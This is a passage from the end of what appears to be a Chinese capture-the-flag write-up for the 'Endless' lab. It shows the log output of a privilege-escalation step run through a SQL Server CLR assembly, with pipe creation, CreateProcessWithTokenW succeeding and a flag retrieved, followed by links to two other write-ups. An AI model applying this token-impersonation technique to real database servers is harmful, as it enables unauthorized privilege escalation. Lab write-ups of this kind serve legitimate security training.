[*] INFO(iZx12evf5cx9zxZ\SQLEXPRESS): Line 0: [*] CreateOutReadPipe Success! out_read:3384 out_write:3428
[*] INFO(iZx12evf5cx9zxZ\SQLEXPRESS): Line 0: [*] CreateErrReadPipe Success! err_read:3324 err_write:832
[*] INFO(iZx12evf5cx9zxZ\SQLEXPRESS): Line 0: [*] CreateProcessWithTokenW Success! ProcessPid:3932
[*] INFO(iZx12evf5cx9zxZ\SQLEXPRESS): Line 0: flag{Clr?no_flag}
```

## 参考

[无间计划 Endless – 春秋云境](https://h0ny.github.io/posts/%E6%97%A0%E9%97%B4%E8%AE%A1%E5%88%92-Endless-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/)

[【原创】Ichunqiu云境 —— Endless(无间计划) Writeup](https://blog.csdn.net/WUfagg/article/details/129684384)
